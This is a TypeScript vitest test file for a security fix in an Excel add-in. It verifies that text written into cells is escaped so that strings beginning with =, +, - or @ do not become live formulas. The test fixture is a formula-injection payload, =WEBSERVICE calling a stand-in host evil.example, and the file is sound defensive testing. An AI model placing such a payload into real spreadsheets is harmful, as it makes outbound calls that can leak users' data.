/**
 * Bug-10611 (SECURITY): the single-value static insert (`insertLiteral`) and
 * the KPI literal writers put text into cells through `range.values`. Office
 * parses a string there that starts with =, +, - or @ as a formula, so source
 * text such as `=WEBSERVICE(...)` became a live formula. Every literal write
 * must go through the one escaping helper (`escapeLiteralStrings`), and a real
 * number (for example -5) must stay a number.
 */
import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import { renderHook } from '@testing-library/react';
import { useExcel } from '../hooks/useExcel';
import type { EvaluatedScorecardKpi } from '../utils/kpiScorecard';
import { staticKpiCellValue } from '../utils/reportBuilderActions';
import { EXCEL_NA_ERROR } from '../utils/dataTypes';
import { insertResultTable } from '../utils/officeSpike';

const PAYLOAD = '=WEBSERVICE("http://evil.example/x")';
const ESCAPED = `'${PAYLOAD}`;

/** An empty sheet that records every `values`, `formulas`, and `numberFormat` write by its anchor cell. */
function makeSheet() {
  const writes: Array<{ row: number; col: number; values: unknown[][] }> = [];
  const formulaWrites: Array<{ row: number; col: number; formulas: unknown[][] }> = [];
  const formatWrites: Array<{ row: number; col: number; numberFormat: unknown[][] }> = [];
  const makeRange = (row: number, col: number, rows = 1, cols = 1) => {
    const empty = Array.from({ length: rows }, () => Array.from({ length: cols }, () => ''));
    const range: Record<string, unknown> = {
      address: 'Sheet1!A1',
      rowIndex: row,
      columnIndex: col,
      load: () => {},
      format: { font: {}, fill: {} },
      conditionalFormats: { add: () => ({ iconSetOrNullObject: {} }) },
      getCell: () => makeRange(row, col),
    };
    let current: unknown[][] = empty;
    let currentFormulas: unknown[][] = empty;
    let currentFormats: unknown[][] = empty;
    Object.defineProperty(range, 'values', {
      get: () => current,
      set: (v: unknown[][]) => { current = v; writes.push({ row, col, values: v }); },
    });
    Object.defineProperty(range, 'formulas', {
      get: () => currentFormulas,
      set: (v: unknown[][]) => { currentFormulas = v; formulaWrites.push({ row, col, formulas: v }); },
    });
    Object.defineProperty(range, 'numberFormat', {
      get: () => currentFormats,
      set: (v: unknown[][]) => { currentFormats = v; formatWrites.push({ row, col, numberFormat: v }); },
    });
    return range;
  };
  const sheet = {
    getRange: () => makeRange(0, 0),
    getRangeByIndexes: (r: number, c: number, rows: number, cols: number) => makeRange(r, c, rows, cols),
  };
  return { sheet, writes, formulaWrites, formatWrites, makeRange };
}

let fake: ReturnType<typeof makeSheet>;

beforeEach(() => {
  fake = makeSheet();
  vi.stubGlobal('Excel', {
    run: async (cb: (ctx: unknown) => Promise<unknown>) =>
      cb({
        workbook: {
          getSelectedRange: () => fake.makeRange(0, 0),
          worksheets: { getActiveWorksheet: () => fake.sheet, getItem: () => fake.sheet },
        },
        sync: async () => {},
      }),
    ConditionalFormatType: { iconSet: 'IconSet' },
    IconSet: { threeTrafficLights1: 'ThreeTrafficLights1' },
    ConditionalFormatIconRuleType: { number: 'Number' },
    ConditionalIconCriterionOperator: { greaterThanOrEqual: 'GreaterThanOrEqual' },
  });
});

afterEach(() => {
  vi.unstubAllGlobals();
});

function allCells(): unknown[] {
  return fake.writes.flatMap(w => w.values.flat());
}

describe('Bug-10611: single-value and KPI literal writers write source text literally', () => {
  it('insertLiteral escapes a formula-leading text value', async () => {
    const { result } = renderHook(() => useExcel());
    await result.current.insertLiteral(PAYLOAD);
    expect(fake.writes.map(w => w.values)).toEqual([[[ESCAPED]]]);
  });

  it('insertLiteral keeps a negative number a number', async () => {
    const { result } = renderHook(() => useExcel());
    await result.current.insertLiteral(-5);
    expect(fake.writes.map(w => w.values)).toEqual([[[-5]]]);
  });

  it('keeps static KPI numbers numeric and emits native Excel NA only for missing trends', () => {
    expect(staticKpiCellValue(-5, 'value')).toBe(-5);
    expect(staticKpiCellValue(0, 'value')).toBe(0);
    expect(staticKpiCellValue(0, 'status')).toBe(0);
    expect(staticKpiCellValue(-1, 'status')).toBe(-1);
    expect(staticKpiCellValue(0, 'trend')).toBe(0);
    expect(staticKpiCellValue(-1, 'trend')).toBe(-1);
    expect(staticKpiCellValue(null, 'value')).toBe('#N/A');
    expect(staticKpiCellValue(undefined, 'value')).toBe('#N/A');
    expect(staticKpiCellValue(null, 'status')).toBe('#N/A');
    expect(staticKpiCellValue(undefined, 'status')).toBe('#N/A');
    expect(staticKpiCellValue(null, 'trend')).toBe(EXCEL_NA_ERROR);
    expect(staticKpiCellValue(undefined, 'trend')).toBe(EXCEL_NA_ERROR);
  });

  it('insertLiteral writes a native NA formula for absent KPI cells while keeping literal #N/A text escaped as text', async () => {
    const { result } = renderHook(() => useExcel());
    await result.current.insertLiteral(EXCEL_NA_ERROR);
    expect(fake.formulaWrites).toEqual([{ row: 0, col: 0, formulas: [['=NA()']] }]);
    expect(fake.formatWrites).toEqual([{ row: 0, col: 0, numberFormat: [['General']] }]);

    await result.current.insertLiteral('#N/A');
    expect(fake.formulaWrites).toHaveLength(1);
    expect(fake.writes[fake.writes.length - 1].values).toEqual([['#N/A']]);
    expect(fake.formatWrites[fake.formatWrites.length - 1].numberFormat).toEqual([['@']]);
  });

  it('insertKpiStatusOnly escapes a text status literal and keeps a numeric one', async () => {
    const { result } = renderHook(() => useExcel());
    await result.current.insertKpiStatusOnly('k', 'Tessallite', { statusLiteral: '-1 bad' });
    await result.current.insertKpiStatusOnly('k', 'Tessallite', { statusLiteral: -1 });
    expect(fake.writes.map(w => w.values)).toEqual([[["'-1 bad"]], [[-1]]]);
  });

  it('insertKpiFormulas (literal mode) escapes the label and keeps value and goal numeric', async () => {
    const { result } = renderHook(() => useExcel());
    await result.current.insertKpiFormulas(
      { id: '1', name: 'k', display_name: '+Margin' }, null, null, 'Tessallite', -2, -5, true,
    );
    const cells = allCells();
    expect(cells).toContain("'+Margin");
    expect(cells).not.toContain('+Margin');
    expect(cells).toContain(-5);
    expect(cells).toContain(-2);
  });

  it('insertKpiFullRow escapes the label', async () => {
    const { result } = renderHook(() => useExcel());
    await result.current.insertKpiFullRow(
      { id: '1', name: 'k', display_name: '@Revenue' }, 'm', null, 'Tessallite', null,
    ).catch(() => null); // the formula cells need a fuller fake; only the label write matters
    expect(allCells()).toContain("'@Revenue");
    expect(allCells()).not.toContain('@Revenue');
  });

  it('insertKpiScorecard (literal rows) escapes text and keeps numbers', async () => {
    const kpis = [{
      id: '1', name: 'k', display_name: PAYLOAD, valueMeasureName: null, goalMeasureName: null,
      cubeEligibility: { eligible: false, reason: 'composite' },
      evaluatedValue: -5, evaluatedGoal: 10, evaluatedStatus: -1,
    }] as unknown as EvaluatedScorecardKpi[];
    const { result } = renderHook(() => useExcel());
    await result.current.insertKpiScorecard(kpis, 'Tessallite');
    const body = fake.writes.find(w => w.row === 1);
    expect(body?.values).toEqual([[ESCAPED, -5, 10, -1]]);
  });

  it('insertResultTable escapes a formula-leading column title and writes native NA for missing KPI trend cells', async () => {
    const sheet = {
      getRangeByIndexes: (r: number, c: number, rows = 1, cols = 1) => {
        const range = fake.makeRange(r, c, rows, cols);
        range.format = { font: {}, autofitColumns: () => {} };
        return range;
      },
      tables: { items: [], load: () => {}, add: () => ({ style: '', getHeaderRowRange: () => ({ format: { font: {} } }) }) },
    };
    vi.stubGlobal('Excel', {
      run: async (cb: (ctx: unknown) => Promise<unknown>) => cb({
        workbook: { worksheets: { getItem: () => sheet, getActiveWorksheet: () => sheet } },
        sync: async () => {},
      }),
    });
    await insertResultTable(['-Margin', 'amount', 'margin_trend'], [['EU', -5, EXCEL_NA_ERROR]], undefined, false, false,
      { sheetName: 'Sheet1', startRow: 0, startCol: 0 });
    expect(fake.writes[0].values).toEqual([["'-Margin", 'amount', 'margin_trend'], ['EU', -5, '']]);
    expect(fake.formulaWrites).toEqual([{ row: 1, col: 2, formulas: [['=NA()']] }]);
  });
});
